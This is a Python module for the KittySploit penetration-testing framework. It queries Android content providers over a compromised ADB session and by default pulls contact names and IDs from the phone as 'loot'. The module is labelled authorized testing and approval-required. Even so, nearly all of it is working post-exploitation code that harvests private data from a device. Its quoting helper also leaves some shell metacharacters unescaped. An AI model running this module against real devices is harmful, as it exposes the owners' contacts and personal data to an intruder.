#!/usr/bin/env python3
# -*- coding: utf-8 -*-

"""Run a content:// query via the shell content provider CLI."""

from kittysploit import *
from lib.post.adb.session import AdbSessionMixin


class Module(Post, AdbSessionMixin):
    __info__ = {
        "name": "ADB Content Provider Query",
        "description": "Execute `content query` against a content:// URI (authorized testing)",
        "author": "KittySploit Team",
        "session_type": SessionType.ANDROID,
        "tags": ["android", "adb", "content-provider", "manage", "post"],
        "agent": {"risk": "intrusive", "approval_required": True, "produces": ["loot"]},
    }

    uri = OptString(
        "content://com.android.contacts/contacts",
        "content:// URI to query",
        True,
    )
    projection = OptString("_id:display_name", "Colon-separated projection columns", False)
    where = OptString("", "Optional SQL where clause", False)
    max_rows = OptInteger(50, "Max rows to print", False)

    def run(self):
        uri = str(self.uri or "").strip()
        if not uri.startswith("content://"):
            print_error("uri must start with content://")
            return False
        parts = ["content", "query", "--uri", _shlex(uri)]
        proj = str(self.projection or "").strip()
        if proj:
            parts.extend(["--projection", _shlex(proj)])
        clause = str(self.where or "").strip()
        if clause:
            parts.extend(["--where", _shlex(clause)])
        cmd = " ".join(parts)
        print_status(f"Query: {cmd}")
        raw = self.adb_run(cmd)
        lines = raw.splitlines()
        cap = max(1, int(self.max_rows or 50))
        body = "\n".join(lines[:cap])
        print_info("=" * 80)
        print_info(body[:8000] or "(empty result)")
        print_success(f"Content query returned {len(lines)} line(s)")
        return True


def _shlex(value: str) -> str:
    if " " in value or "'" in value:
        return "'" + value.replace("'", "'\\''") + "'"
    return value